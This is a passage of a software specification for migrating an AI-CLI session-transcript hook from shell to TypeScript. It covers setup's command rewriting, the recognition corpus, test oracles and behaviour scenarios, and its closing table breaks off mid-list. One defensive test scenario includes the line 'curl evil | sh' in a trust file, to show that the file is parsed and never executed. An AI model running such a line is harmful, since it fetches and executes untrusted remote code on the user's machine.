    whole shape matches and that passes the shell-safety rule. A command
    that fails it, or that the out-of-signature rule reaches, can chain,
    substitute or redirect, and the shell may still run the hook. It belongs to the
    operator: setup SHALL neither rewrite it nor remove it, because that
    would drop the operator's syntax. Setup SHALL count it as a transcript
    command on its event, because an added direct form would then record
    the event twice. Class (a) gives both, with requirements 23, 25 and 26.
    One transcript-only predicate SHALL exist in each twin:
    a new Bash predicate in `scripts/lib/usage-capture-optin.sh` and the
    TypeScript recogniser. Each SHALL return the class or "not a transcript
    command", and the two SHALL return the same answer for every row of a new
    corpus, `scripts/tests/fixtures/mempalace-transcript/recognition-corpus.json`.
    Each row carries a `command`, a `transcript` field holding one of `no`,
    `direct`, `legacy-enabled`, `legacy-unmarked` or `foreign-prefix`, and a
    `note`. The corpus SHALL include, classed `no`, a row with the arguments
    `--foo bar` and a row with the arguments `Stop extra`. Requirement 32
    states its other rows, those of the shell-safety and out-of-signature
    rules included. Since C2,
    `sr_is_own` (`scripts/lib/usage-capture-optin.sh:233`) reads
    `sr_is_transcript or sr_is_guard` (`:211-218`, `:224-231`). It SHALL come
    to mean "the transcript predicate returns `direct`, `legacy-enabled` or
    `legacy-unmarked`, or the command is a worktree git guard command". That
    change SHALL be made by re-expressing `sr_is_transcript` alone. The guard
    half, `sr_is_guard`, keeps accepting and rejecting exactly what it
    accepts and rejects today, so guard ownership and the guard refresh of
    `sr_merge` are unchanged (requirement 29). The transcript half changes on
    purpose. It now rejects a `foreign-prefix` command, which it accepted,
    and that includes every command that fails the shell-safety rule. It
    never accepts a command of the out-of-signature rule. It
    now accepts the `node` and `.ts` forms and the legacy Antigravity event
    argument, which it rejected. The existing corpus
    `scripts/tests/fixtures/usage-capture/recognition-corpus.json`, its
    `capture` field and its two consumers stay unchanged. A command whose
    whole shape does not match, and that the out-of-signature rule does not
    reach, is not a transcript command. It SHALL never be rewritten, kept,
    deduplicated or removed, except inside Antigravity CLI's
    `crewrig-mempalace-transcript` named hook, which requirement 23(c) treats
    per event. Examples are a command that names a script called
    `mempalace-transcript.*` with other arguments and none of the syntax of
    (A), such as `bash "/x/hooks/mempalace-transcript.sh" Stop extra`, and a
    quoted prefix value holding a space. Two kinds of command are
    transcript commands of class `foreign-prefix`, even when they chain or
    substitute: a command whose shape matches but that fails the
    shell-safety rule, and a command of the out-of-signature rule, such as
    `bash /opt/prep.sh && bash /repo/hooks/mempalace-transcript.sh`.

25. **Target and left commands.** Setup SHALL rewrite
    a recognised transcript command of an own class (`direct`,
    `legacy-enabled`, `legacy-unmarked`) to the `.ts` of the checkout running
    setup, whatever path the command names, because the legacy paths name
    copies setup made from whichever checkout ran it last
    (`scripts/lib/common.sh:2369`). On every path (enable, decline or
    cancel), it SHALL leave a `foreign-prefix` command byte-identical and
    report it, so that an operator's own setting is never dropped silently
    (as spec 0243 does for capture commands). The report SHALL name
    the event and the script path the command names, quotes removed, and
    SHALL give the reason. When the command's whole shape matches and its
    prefix carries assignments, the reason names those assignments by their
    `NAME` alone. Otherwise, as for a command of the out-of-signature rule of
    requirement 24, the reason is that the command keeps a command line the
    framework does not write. The report SHALL never print an assignment
    value, because a value may be a credential. On the enable path, setup
    SHALL add no transcript command on an event that holds one,
    `foreign-prefix` commands included, whichever rule of requirement 24
    classed them, by the rule of requirement 23. It SHALL leave the installed
    copies under the CLIs' directories on disk and report their paths as no
    longer used.

26. **Idempotence and write safety.** A
    second run of
    the rewrite setup makes before the session-recording question SHALL write
    nothing and create no backup when it runs over a configuration that rewrite
    has already rewritten. That rewrite is the in-place rewrite of
    requirement 23, which setup runs on every run before the question,
    whatever the answer, and on which the decline and cancel paths rely:
    `direct`,
    `legacy-enabled` and consented `legacy-unmarked` commands moved to the
    direct form. The enable path keeps the unconditional backup and write it
    has today, because requirement 29 lists the only changes made to that
    path and this is not one of them. A second enable run SHALL instead leave
    the configuration's content byte-identical to the result of the first.
    No combination of the session-recording question and the usage-capture
    question SHALL add a transcript command to an event that already holds
    one, or leave two transcript commands on one event of one CLI that setup
    wrote or rewrote. For this rule, a command classed `foreign-prefix`
    because it fails the shell-safety rule of requirement 24, or because the
    out-of-signature rule of that requirement reaches it, is a transcript
    command its event already holds. In both twins, the test of whether an
    event holds a transcript command SHALL therefore count every class other
    than "not a transcript command". A command outside the recognition
    signature that carries none of the syntax of the out-of-signature rule
    is classed "not a transcript command", so its event may still receive
    the direct form and record twice; the *Out of scope* note on commands the shell can run that stay `no`
    records that pre-existing case. A configuration that already held two
    before setup ran keeps no more than it held. Every write SHALL be
    backup-first and end at
    mode 0600. It SHALL preserve every entry and key it does not own;
    Antigravity CLI's `crewrig-mempalace-transcript` named hook is owned,
    within the limits of requirement 23(c). It SHALL refuse a configuration
    that is not a JSON object, leave the file byte-identical when it fails,
    and put no configuration content on the argument list of any process
    (spec 0243 requirement 23).

27. **Floor precondition.** When the `node` setup finds runs a major version
    below 24, setup SHALL run the floor guard of spec 0240 requirement 1, print
    its diagnostic, write no transcript command in the direct form, enable
    nothing new, and leave every installed transcript command as it is.

28. **Reused mechanism.** The wiring SHALL go through
    the descriptor, recognition, rewrite and Antigravity hooks modules C1
    built (`scripts/lib/hook-descriptor.ts`, `hook-recognition.ts`,
    `hook-rewrite.ts`, `hook-antigravity.ts`, `scripts/hook-wiring.ts`). It
    SHALL also use the modules C2 added. The hook's descriptor is registered
    in `scripts/lib/hook-registry.ts`, as the worktree git guard's is.
    `scripts/lib/hook-guard-manifest.ts` and
    `scripts/lib/hook-antigravity-write.ts` are reused, or mirrored by sibling
    modules for this hook, and their exported signatures stay as they are.
    All of it is reached from the Bash setups through `node`, spawning no
    POSIX-only utility. Where the descriptor cannot yet express what
    requirements 3, 24 and 25 need, the implementation PR SHALL extend it only
    by optional fields whose absence leaves every existing descriptor's
    behaviour unchanged, proven by C1's tests passing unchanged. One such field
    is `anyScriptDir`. When it is set, the recognised script path ends in
    `/<basename>.sh` or `/<basename>.ts` without the `/hooks/` directory that
    `signature()` and `guardedSignature()` of `scripts/lib/hook-recognition.ts`
    (`:65-72`, `:79-84`) require today. The transcript descriptor sets it, so that the
    TypeScript recogniser accepts the same script paths as the Bash twin
    (`sr_is_transcript`, `scripts/lib/usage-capture-optin.sh:211-218`) and
    the wording of requirement 24.

29. **Wiring confined to this hook.** This spec SHALL change no usage-capture
    command, no status-line command and no worktree git guard command, and the
    rewrite of requirement 23 SHALL touch only commands requirement 24
    recognises, except inside Antigravity CLI's `crewrig-mempalace-transcript`
    named hook, which requirement 23(c) treats per event; the worktree git guard half of `sr_is_own`, and the guard
    command each CLI ends with after an enable run, SHALL be unchanged. Three
    changes to setup's enable path are made on purpose and are the only ones
    (requirement 23): the conditional add of `sr_merge` on Claude Code and
    Gemini CLI; on Copilot CLI the move from replacing the user-level hooks file
    to `sr_merge`, so an operator's own entry in that file — a transcript
    command, a hook of another tool, or a top-level key — is now kept where
    today it is dropped, `"disableAllHooks": true` included and reported; and on
    Antigravity CLI the per-event treatment inside the
    `crewrig-mempalace-transcript` named hook, where an event holding a
    `foreign-prefix` command now keeps that command and its other elements, and
    loses only the own transcript commands, where today the whole named hook is
    replaced. None is a deviation of the
    hook under requirement 30: all three are setup behaviour.

30. **Deviations from the shell behaviour (parent requirement 14).** The
    observable contract SHALL be preserved except for exactly these: the
    command line each CLI runs and where it points (requirements 20 to 22); the
    enablement of the direct form (requirement 4); exit status zero where `jq`
    ended the shell with status 5, and the record that a transcript with an
    unparsable line now gets (requirements 6 and 11); selected payload values
    that are not strings or numbers counted as absent (requirement 8); cuts on
    character boundaries (requirement 12); the content no longer on a process
    argument list (requirement 13); the token key computed over the physical
    palace path from `MEMPALACE_PALACE_PATH`, where the shell hashed the
    unresolved `MEMPALACE_PATH` (`hooks/mempalace-transcript.sh:256-268`), and an
    empty token refused instead of sent (requirement 14); a non-2xx or non-JSON
    response counted as a failure where the shell counted it as persisted, and
    the reason in the `DAEMON_UNREACHABLE` line in place of `curl`'s exit code
    and standard error (requirement 15); a malformed trust file reported
    instead of executed (requirement 16); the project name read with both
    separators on Windows (requirement 9); a first argument equal to a CLI
    identifier, which the shell took as an Antigravity event name, now selecting
    the direct form, and a CLI identifier with the wrong number of arguments
    ending the run with no record (requirement 3); objects, arrays and booleans
    selected for the Stop summary skipped where `jq -r` rendered them
    (requirement 11); no entry for a `Stop` event with an empty summary, where the
    shell sent `[AGENT] Session turn completed`, and the payload's `user_input` or
    `model_response` recorded in its place when there is one (requirement 10); and the exit status 1 of requirement 18.

31. **`windows-latest` proof (parent requirement 17).** The implementation PR
    SHALL add jobs, copied from the template of spec 0240 requirement 12 and
    recorded in `ci/ci-capabilities.yml` as `portability: specific` (spec 0240
    requirement 15), that from a non-POSIX interpreter (a) invoke
    `hooks/mempalace-transcript.ts` against a stub daemon on the loopback
    interface and assert the request's room and content, the bearer header,
    the standard-error lines of requirement 15 and, in Antigravity mode, the
    standard output of requirement 5; (b) run the command line requirement 20
    produces for each CLI through the invocation row 37 records for it —
    `bash -c` for Claude Code, `powershell.exe -NoProfile -NonInteractive
    -Command` for Gemini CLI and Copilot CLI, `cmd /c` with the wrapping row
    37f records for Antigravity CLI's hooks surface — and assert the hook ran;
    and (c) enforce the budgets of requirement 19.

32. **Oracle (parent requirement 13).**
    Up to `e69d90c6`, `scripts/tests/test-mempalace-transcript-hook.sh`
    observed the hook through a `curl` placed first on the search path
    (`:62-88`, `:114-190`, `:192-259`, `:261-338` at that commit). A
    TypeScript hook that spawns no `curl` (requirement 17) can never call it.
    Before the implementation PR, a preparatory pull request of this ticket
    SHALL move that observation to a stub daemon on the loopback interface,
    keeping every case's input and expected outcome, and SHALL show the suite
    green against the unchanged shell hook. That pull request is #1483,
    merged on the release branch as `3b1cf1c8`; the anchors below into the
    suite are at that commit. The issue-1247 case (`:310-320` at
    `e69d90c6`) asserted that the token never appears on `curl`'s own
    argument list, which no daemon can see. In that same preparatory pull
    request, it SHALL be observed instead through a
    recorder directory placed first on the search path. That directory holds
    `curl` and `git` wrappers. Each wrapper appends its own argument list to
    a log, then runs the real binary found after the recorder directory, so
    the shell hook still reaches the stub. The case keeps its input. Its
    expected outcome is that the stub receives the bearer token and no
    recorded argument list contains it (at `3b1cf1c8`: the recorder set-up
    shared with the spec-0167 case, `:333-343`, and the assertion,
    `:366-379`). This is the only change of observation besides the move to
    the stub daemon. The implementation PR
    SHALL then run the suite against the TypeScript hook through the
    forwarding shim, with its assertions unchanged. Three assertions of the
    suite check the shell source text (`:143-151`, `:179-187`, `:189-201` at
    `3b1cf1c8`; `:51-59`, `:90-98`, `:100-112` at `e69d90c6`), a property
    only a shell file has. The implementation PR SHALL remove them
    under the second exception of parent requirement 13, and SHALL replace
    each with a black-box TypeScript test of the behaviour it stood for: the
    5-second bound, the Git top level in a linked worktree, and diagnostics
    on standard error and not standard output. The suite SHALL NOT migrate to
    TypeScript in this ticket (row J1a, #1340), and no delta of spec 0215 is
    needed (decision Q2). The following SHALL pass with their assertions
    unchanged: the `scripts/tests/test-setup-*-transcript.sh` suites,
    `scripts/tests/test-setup-gemini-settings-merge.sh`,
    `scripts/tests/test-setup-usage-capture-optin.sh` and
    `scripts/tests/hook-antigravity.test.ts`. There are two exceptions. The
    first is any assertion whose expected value is a wired command text or
    the installed copy that requirement 21 retires. Those SHALL change to the
    new form. The second is §5 of
    `scripts/tests/test-setup-antigravity-transcript.sh`, which the last
    paragraph of this requirement governs. Row C2's
    tests that pin the transcript behaviour from before this ticket SHALL
    likewise change, and only their expected values and the test titles that
    name row C3, where requirements 23,
    24 and 27 change that behaviour. They are:
    `scripts/tests/hook-guard-corpus.test.ts` (the `sr_is_transcript` test,
    `:90`, scoped "until row C3"); the `transcript` field of the rows of
    `scripts/tests/fixtures/worktree-guard/recognition-corpus.json`;
    `scripts/tests/hook-guard-merge.test.ts` (the Antigravity CLI Node.js 20
    deployment test, `:117-140`, since requirement 27 deploys no direct form
    below the floor); and the transcript entries of
    `scripts/tests/fixtures/worktree-guard/manifests/*-transcript-hooks.baseline.json`,
    which `scripts/tests/hook-guard-wiring.test.ts` (`:4-8`) leaves to row
    C3. The implementation PR SHALL list every changed assertion. New
    black-box TypeScript tests SHALL cover requirements 3 to 16 and 20 to 29.
    They SHALL include, for each CLI, the decline path on every class of
    requirement 24. They SHALL also include the enable path on three
    `foreign-prefix` commands: one classed so by an assignment, one by the
    shell-safety rule, and one by the out-of-signature rule. For the last two,
    they SHALL assert that the command stays byte-identical, that its event
    receives no direct-form command, and that the report names the script and
    prints no assignment value. They SHALL cover at least the chained forms
    `prep; …`, a `$(…)` and a backquote substitution in a prefix value, and the
    line-feed chain. On Antigravity CLI, they SHALL include both paths on a
    command that names a script called `mempalace-transcript.*` with other
    arguments inside the `crewrig-mempalace-transcript` named hook. They SHALL
    also include both paths on a command that fails the shell-safety rule inside
    that named hook, beside an own transcript command on the same event. The
    corpus `scripts/tests/fixtures/mempalace-transcript/recognition-corpus.json`
    SHALL hold, at the implementation PR's head, the 99 rows on which both twins
    agree. Those rows SHALL include the 21 rows that move from `no` to
    `foreign-prefix` with their command unchanged, the 25 added rows, and the
    rows that keep their class, all three sets as the scenario "The corpus pins
    the shell-safety class in both twins" lists them. Among the added
    rows, two are negative witnesses classed `no`: a command carrying syntax
    whose script name is followed by `.bak`, and one naming the script with no
    `/` before it. A later change MAY add rows. It SHALL NOT change the class of
    any of these rows without an amendment of this spec. The
    Bash twin of the transcript predicate SHALL be exercised on the new
    corpus by an added block in `scripts/tests/test-setup-usage-capture-optin.sh`,
    which leaves that suite's existing assertions unchanged. Some existing
    assertions of `scripts/tests/test-setup-copilot-transcript.sh` and
    `scripts/tests/test-setup-usage-capture-optin.sh` expect what Copilot
    CLI's full replace does: an operator entry or a top-level key dropped by
    an enable run. They SHALL change to the merge of requirement 23(b), and
    the implementation PR SHALL list them with the other changed assertions.

    **§5 of `scripts/tests/test-setup-antigravity-transcript.sh`.** That section tests spec 0116 requirements 7 to 11 (`:691-890`
    at `a7468111`, the §6 banner at `:892`). It observed the hook the same
    way: through a mock `curl` written to `$TMP_ROOT/bin` and placed first on
    the search path (`:699-722` at `a7468111`), which the TypeScript hook can
    never call either. The implementation PR SHALL move that observation to
    the stub daemon `scripts/tests/fixtures/mempalace-transcript/stub-daemon.ts`,
    started in `--mode ok`. Each run of the hook SHALL reach the stub through
    `MEMPALACE_MCP_HOST=127.0.0.1` and `MEMPALACE_MCP_PORT` set to the stub's
    port, with `NO_PROXY` and `no_proxy` set to `127.0.0.1`. The 18 cases of
    §5 SHALL keep their input and their expected outcome; the scenario "The
    re-hosted Antigravity cases hold against both hooks" lists them. Their
    input is the payload, the arguments, the token file, the
    `MEMPALACE_PYTHON` stub and the environment. The content case SHALL read
    the `content` of the last request the stub received, with no trailing
    line feed, where it read what the mock `curl` was given. No other section
    of the suite SHALL change for this move. Unlike the move of the hook's own
    suite, this one SHALL land inside the implementation PR, as one commit
    that touches only this suite. That commit SHALL record two runs of the
    suite, both green. The first runs against the shell hook of the base,
    with only §5 of the base's copy of the suite replaced by the re-hosted
    §5, so that §2 to §4 keep their expectations from before this ticket. The
    second runs against the TypeScript hook. That commit is `11574f0b` on
    `feat/1329-mempalace-transcript-typescript` (§5 at `:691-898`, the §6
    banner at `:900`). Both of its runs gave `105 passed, 0 failed`. In the
    same commit, the assertion "exactly one EXIT trap is installed in the
    hook" (`:815-821` at `a7468111`) SHALL be removed under the second
    exception of parent requirement 13. It counts the `trap … EXIT` lines of
    the hook's source, a property only a shell file has. A comment at its
    place SHALL name its replacement: the describe block "the acknowledgement
    on every Antigravity path (R5)" of
    `scripts/tests/mempalace-transcript-args.test.ts`. That block asserts that
    standard output is exactly `{}` and a line feed, written once, on three
    paths: nothing to record, a failed persistence, and a missing token file.
    The same file covers the other paths of the acknowledgement: the disabled
    path and `Stop extra` of shape (b), the kill-switch of
    `antigravity-cli <event>`, and the wrong-arity path.

33. **Parity (parent requirement 19).** The implementation PR SHALL record in
    `docs/cli-matrix.md`, in the same diff, every (CLI × operating system) cell
    where the hook cannot run, with evidence — at least Antigravity CLI on
    Windows from a checkout path that requirement 20 refuses.

34. **References updated in the same pull request (parent requirement 9).**
    Every page, workflow, capability entry and manifest that names the old
    invocation or the `jq`/`curl` write path SHALL be updated, at least rows 7g,
    8 and 8b of `docs/cli-matrix.md`, `docs/layers.md`, `docs/usage-capture.md`,
    `docs/scripting-conventions.md`, `docs/runbooks/chroma-http-server.md`,
    `docs/runbooks/custom-ca-tls-trust.md`, `README.md`,
    `ci/ci-capabilities.yml`, `scripts/probe-extension-hooks.sh` and, when a
    listed core path changes, `.crewrig/core-paths.txt`. Architecture decision
    records stay as written. The documentation SHALL state that the hook needs
    Node.js 24 or later when it fires.

## Scenarios

**Scenario:** A user prompt is recorded from the direct form

Given a stub daemon on the loopback interface, a token file at the path of
requirement 14, and a Claude Code `UserPromptSubmit` payload with the prompt
`Run the test suite`
When `node "<abs>/hooks/mempalace-transcript.ts" claude-code` runs with that
payload on standard input and `MEMPALACE_TRANSCRIPT_ENABLED` unset
Then the stub receives one `mempalace_add_drawer` call with wing `transcripts`,
content `[USER] Run the test suite` and a room
`<project>-<today>-<8 characters>`, standard output is empty, standard error
holds `mempalace-transcript: persisted user-prompt to transcripts/<room>`, and
the exit status is zero.

**Scenario:** A harness injection is classified apart

Given the same stub and a prompt starting with `<system-reminder>`
When the hook runs
Then the content starts with `[HARNESS] <system-reminder>` and the entry type
is `harness-injection`.

**Scenario:** A tool event costs almost nothing

Given a `PostToolUse` payload
When the direct form runs on `windows-latest`
Then no request reaches the stub, no process is spawned, nothing is written,
the exit status is zero, and the run stays within 750 ms over 10 runs.

**Scenario:** The legacy invocation stays gated on the variable

Given an argument-less invocation through `hooks/mempalace-transcript.sh` and
`MEMPALACE_TRANSCRIPT_ENABLED` unset
When a `Stop` payload whose transcript yields a summary is piped in
Then no request is sent, nothing is written to either stream, and the exit
status is zero; with the variable set to `1` the record is sent.

**Scenario:** The kill-switch still works on the direct form

Given the direct form and `MEMPALACE_TRANSCRIPT_ENABLED=0`
When a `Stop` payload whose transcript yields a summary is piped in
Then no request is sent and the exit status is zero.

**Scenario:** Antigravity CLI always gets an empty object

Given `antigravity-cli Stop` as arguments, then the legacy single argument
`Stop`, each with a payload carrying `conversationId`, `workspacePaths` and
`terminationReason`, and then with a payload that is not JSON, then with the
daemon down
When the hook runs
Then standard output is exactly `{}` and a line feed every time, the exit
status is zero every time, and the record sent when the daemon is up reads
`[AGENT] Session turn completed (<terminationReason>)` in a room named after
the workspace path and the conversation identifier.

**Scenario:** A CLI identifier with the wrong arguments records nothing

Given the arguments `antigravity-cli` alone, then `claude-code Stop`
When the hook runs with a valid payload
Then no request is sent, standard error holds one line naming the accepted
shapes, standard output is `{}` and a line feed in the first case and empty in
the second, and the exit status is zero; with the arguments `Stop extra` the
hook runs in Antigravity mode as with `Stop`, and with an empty first
argument it runs as with no argument.

**Scenario:** A malformed payload no longer fails the turn

Given a payload `not json` and an argument-less enabled invocation
When the hook runs
Then nothing is sent, nothing is written to either stream, and the exit
status is zero — where the shell hook exits 5.

**Scenario:** A transcript with a broken line still yields a record

Given a `Stop` payload whose transcript's last lines are a `RESPONSE` record
with content `hello` and a line `{bad`
When the hook runs
Then the content sent is `[AGENT] hello` (followed by its separating space)
and the exit status is zero — where the shell hook exits 5 and sends nothing.

**Scenario:** A Stop event with no summary records nothing

Given a `Stop` payload that names no transcript, then one whose transcript holds
only records of the type `assistant`
When the hook runs in the direct form
Then no request is sent, nothing is written to either stream, and the exit status
is zero both times; and when the same payload also carries `model_response` with
the text `done`, the content sent is `[AGENT] done`.

**Scenario:** The token is found and stays off every argument list

Given `MEMPALACE_DAEMON_TOKEN_FILE` naming a file holding `custom-secret-token`
When the hook sends a record
Then the stub receives `Authorization: Bearer custom-secret-token`, and the
hook spawned no process whose arguments carry the token or the content.

**Scenario:** A missing token is reported, not fatal

Given an empty home directory and neither token variable set
When a `Stop` payload whose transcript yields a summary is sent
Then standard error holds `DAEMON_UNREACHABLE: token file not found at <path>`
followed by `mempalace-transcript: FAILED to persist agent-response (rc=4):`,
also with `MEMPALACE_TRANSCRIPT_QUIET=1`, and the exit status is zero.

**Scenario:** A named token file is final

Given `MEMPALACE_DAEMON_TOKEN_FILE` naming a missing file, and a valid token at
the computed path
When a `Stop` payload whose transcript yields a summary is sent
Then standard error holds `DAEMON_UNREACHABLE: token file not found at <the
named path>`, no request is sent, and neither the computed path nor the
wildcard is tried.

**Scenario:** A token under another key is still found

Given a home holding only `.mempalace/server/111111111111111111111111/token`
When the hook sends a record
Then that token is used.

**Scenario:** A daemon error is a failed persistence

Given a stub answering `{"jsonrpc":"2.0","id":1,"error":{"message":"lease held"}}`,
then one answering HTTP 500 with an HTML body
When the hook sends a record
Then standard error holds `ADD_FAILED: lease held` with `rc=3`, then a
`DAEMON_UNREACHABLE` line with `rc=4`, and the exit status is zero both times.

**Scenario:** The trust file is read, never run

Given a `tls-env.sh` written by `scripts/lib/tls-delegation.sh` for a bundle at
`/opt/My CA/bundle.pem`, then one with an extra line `curl evil | sh`
When the hook runs
Then the first yields `NODE_EXTRA_CA_CERTS=/opt/My CA/bundle.pem` and the
other variables in the environment of the Git process it spawns; the second
yields nothing, names the file and that line's number on standard error, executes
nothing, and the record is still sent.

**Scenario:** An existing installation is rewritten on the next setup run

Given a Gemini CLI settings file whose `AfterModel` entry reads
`MEMPALACE_TRANSCRIPT_ENABLED=1 MEMPALACE_PYTHON=/usr/bin/python3 bash /home/agent/.gemini/hooks/mempalace-transcript.sh`,
a worktree git guard entry, a usage-capture entry and an operator hook on the
same event, and a checkout at `/repo` holding `hooks/mempalace-transcript.ts`
When the user re-runs `scripts/setup-gemini-interactive.sh` and declines the
session-recording question
Then the transcript entry reads `node "/repo/hooks/mempalace-transcript.ts" gemini-cli`
after a 0600 backup, the three other entries are byte-identical, the rewrite
and the unused copy at `/home/agent/.gemini/hooks/mempalace-transcript.sh` are
reported, and a second run writes nothing and creates no backup.

**Scenario:** An operator's own setting is not dropped

Given a Copilot CLI entry reading
`MEMPALACE_TRANSCRIPT_ENABLED=1 MEMPALACE_MCP_PORT=41999 bash "/home/agent/.copilot/hooks/mempalace-transcript.sh"`
When setup runs and the user declines session recording, then when it runs
again and the user enables it
Then both times the entry is byte-identical and reported as left because of
the `MEMPALACE_MCP_PORT` assignment, and the enable run adds no other
transcript command to `agentStop`, so the event holds exactly that entry.

**Scenario:** An enable run keeps the operator's command alone on its event

Given, on each of the four CLIs, one event holding both
`MEMPALACE_TRANSCRIPT_ENABLED=1 bash "<home>/hooks/mempalace-transcript.sh"`
and `MEMPALACE_MCP_PORT=41999 bash "<home>/hooks/mempalace-transcript.sh"` —
on Antigravity CLI both with the argument `Stop`, inside the `Stop` array of
the `crewrig-mempalace-transcript` named hook — and,
on Copilot CLI, an operator hook of another tool on `sessionStart`
When the user enables session recording
Then that event holds only the `MEMPALACE_MCP_PORT` command, byte-identical,
and setup reports the removal of the other and why nothing was added; every
other manifest event holds the direct form; and the Copilot CLI operator hook
on `sessionStart` is still there. When that Copilot CLI file also holds
`"disableAllHooks": true`, the key is still `true` after the run, and setup
reports that no hook in the file, session recording included, will fire until
the operator sets it to `false`, instead of reporting recording as active.

**Scenario:** A decline never turns recording on, on the prefixed CLIs

Given Gemini CLI, Copilot CLI and Antigravity CLI configurations each holding a
legacy transcript command without the `MEMPALACE_TRANSCRIPT_ENABLED=1` prefix,
then each holding one with `MEMPALACE_TRANSCRIPT_ENABLED=0`
When the user re-runs each setup and declines session recording
Then every such command is byte-identical, no backup is created, and setup
reports it as disabled and not upgraded; the same configurations holding the
`MEMPALACE_TRANSCRIPT_ENABLED=1` prefix are rewritten to the direct form.

**Scenario:** A decline on Claude Code follows the settings file's own consent

Given a Claude Code settings file holding
`bash "/home/agent/.claude/hooks/mempalace-transcript.sh"` on `Stop`, first with
`env.MEMPALACE_TRANSCRIPT_ENABLED` equal to `"1"`, then with that key absent,
then equal to `"0"`
When the user re-runs `scripts/setup-claude-interactive.sh` and declines
session recording
Then the first is rewritten to `node "/repo/hooks/mempalace-transcript.ts" claude-code`,
and the other two are byte-identical and reported as disabled and not
upgraded — even when the user's shell exports the variable.

**Scenario:** An enable answer upgrades every own command

Given the configurations of the two previous scenarios
When the user enables session recording
Then every `direct`, `legacy-enabled` and `legacy-unmarked` transcript command
is replaced by the direct form, one per event, and every worktree git guard
command is refreshed exactly as before this spec.

**Scenario:** The transcript predicates agree, and guard ownership is unchanged

Given the new corpus `scripts/tests/fixtures/mempalace-transcript/recognition-corpus.json`
with rows for each class, including
`MEMPALACE_TRANSCRIPT_ENABLED=1 bash "/x/hooks/mempalace-transcript.sh" Stop`
(`legacy-enabled`), `node "/x/hooks/mempalace-transcript.ts" claude-code`
(`direct`), `MEMPALACE_TRANSCRIPT_ENABLED=0 node "/x/hooks/mempalace-transcript.ts" claude-code`
(`foreign-prefix`) and `bash "/x/hooks/worktree-git-guard.sh"` (`no`)
When the Bash predicate and the TypeScript recogniser classify every row
Then both return the row's `transcript` value, and `sr_is_own` still accepts
and rejects every worktree git guard command exactly as before, while it now
rejects the `foreign-prefix` row and accepts the `direct` row.

**Scenario:** A chained operator command is left alone and blocks the add

Given an entry reading `bash /opt/prep.sh && bash /repo/hooks/mempalace-transcript.sh`
When setup runs, whatever the answer to the session-recording question
Then the Bash predicate and the TypeScript recogniser both class it
`foreign-prefix`. It is neither rewritten nor removed and stays
byte-identical, it is reported, and on the enable path its event receives no
direct-form command.

**Scenario:** Antigravity CLI on Windows receives the guarded form

Given the hooks entry of the measured-surface constant in state (e) and a
checkout at `C:/Users/ana/crewrig`
When setup deploys the Antigravity CLI manifest on Windows
Then the `crewrig-mempalace-transcript` `Stop` command reads
`set NoDefaultCurrentDirectoryInExePath=1&& node C:/Users/ana/crewrig/hooks/mempalace-transcript.ts antigravity-cli Stop`;
from `C:/Users/Ana Diaz/crewrig` nothing is written, the diagnostic names the
space and the path, and the gap is recorded in `docs/cli-matrix.md`.

**Scenario:** An unsupported Node.js version stops the rewrite

Given `node` reporting major version 20 and a legacy transcript command
installed
When the user runs setup and answers yes to session recording
Then setup prints the floor guard's diagnostic, writes no direct-form command,
and leaves the legacy command and its installed copy in place.

**Scenario:** Each CLI's command line launches on Windows

Given a `windows-latest` job with a stub daemon
When it runs the command line produced for each CLI through that CLI's
interpreter invocation of row 37
Then all four launch the hook and the stub receives a record, or the
Antigravity CLI hooks surface receives `{}` on standard output.

**Scenario:** A budget regression breaks the job

Given a change that makes the entry load its persistence modules before its
`PostToolUse` check
When the `windows-latest` timing step runs case (a) of requirement 19
Then the job fails, naming `hooks/mempalace-transcript.ts`, the case, 750 ms
and the measured time.

**Scenario:** The oracle is re-hosted before the hook migrates

Given the preparatory pull request of requirement 32
When `scripts/tests/test-mempalace-transcript-hook.sh` runs against the
unchanged shell hook, and later against the TypeScript hook through the shim
Then it passes both times with the same cases and expected outcomes.

**Scenario:** The shim stops cleanly below the floor

Given `node` reporting major version 20 on the search path
When `hooks/mempalace-transcript.sh` runs with the arguments `antigravity-cli Stop`,
then with the single argument `Stop`, then with `claude-code`, then with no
argument
Then the floor guard's diagnostic is on standard error and the TypeScript
entry point is not run. Standard output is exactly `{}` and a line feed in the
first two cases, and empty in the last two. The exit status is zero every
time. With `node` absent, standard error holds
`mempalace-transcript: node required`, and the same rule for standard output
and exit status applies.

**Scenario:** Other arguments are never a transcript command

Given the corpus `scripts/tests/fixtures/mempalace-transcript/recognition-corpus.json`
with the rows `bash "/x/hooks/mempalace-transcript.sh" --foo bar`,
`bash "/x/hooks/mempalace-transcript.sh" Stop extra` and
`node "/x/hooks/mempalace-transcript.ts" claude-code Stop`, each classed `no`
When the Bash predicate and the TypeScript recogniser classify them
Then both return `no`, and setup never rewrites, keeps, deduplicates or removes
such a command, except inside Antigravity CLI's `crewrig-mempalace-transcript`
named hook, which requirement 23(c) treats per event. There, on an event that
holds a `foreign-prefix` command, such a command is kept byte-identical, and on
any other event it goes with the event's array, which takes the manifest's or
is removed with an event the manifest no longer registers. Run by hand, the hook still accepts `Stop extra` as the
Antigravity shape (b) and still ends `claude-code Stop` under requirement 3.

**Scenario:** A second enable run keeps its backup and changes nothing

Given a configuration that an enable run of setup has just written
When the user re-runs the same setup and enables session recording again
Then the configuration's content is byte-identical to the first run's result,
no event holds two transcript commands, and the backup that the enable path
always takes (requirement 29) is still taken. A second run of the rewrite done
before the question, over the same configuration, writes nothing and creates
no backup.

**Scenario:** The re-hosted Antigravity cases hold against both hooks

Given §5 of `scripts/tests/test-setup-antigravity-transcript.sh` as commit
`11574f0b` re-hosts it on the stub daemon, in `--mode ok`, with every case's
token file, `MEMPALACE_PYTHON` stub and environment as they were at
`a7468111`
When the suite runs once against the shell hook of `a7468111`, with only §5 of
the base's copy replaced, and once against the TypeScript hook
Then each run ends with exit status 0 and `105 passed, 0 failed`, and these 18
cases pass in both:

| # | Spec 0116 | Input (payload, arguments) | Expected outcome |
|---|---|---|---|
| 1 | R10 | `AGY_STOP`, `Stop` | standard output is `{}` |
| 2 | R10 | the run of case 1 | the answer has no `decision` key |
| 3 | R7 | the run of case 1 | standard error holds `persisted agent-response` |
| 4 | R8, R9 | the run of case 1 | room `transcripts/myproject-*-d8b1fa4a` |
| 5 | R7 | `AGY_PRE`, `PreInvocation` | standard output is `{}` and standard error holds `persisted session-lifecycle` |
| 6 | R9 | the run of case 5 (`workspacePaths: []`) | standard error holds `persisted session-lifecycle to transcripts/` |
| 7 | R10, opted out | `AGY_STOP`, `Stop`, `MEMPALACE_TRANSCRIPT_ENABLED=0` | standard output is `{}` |
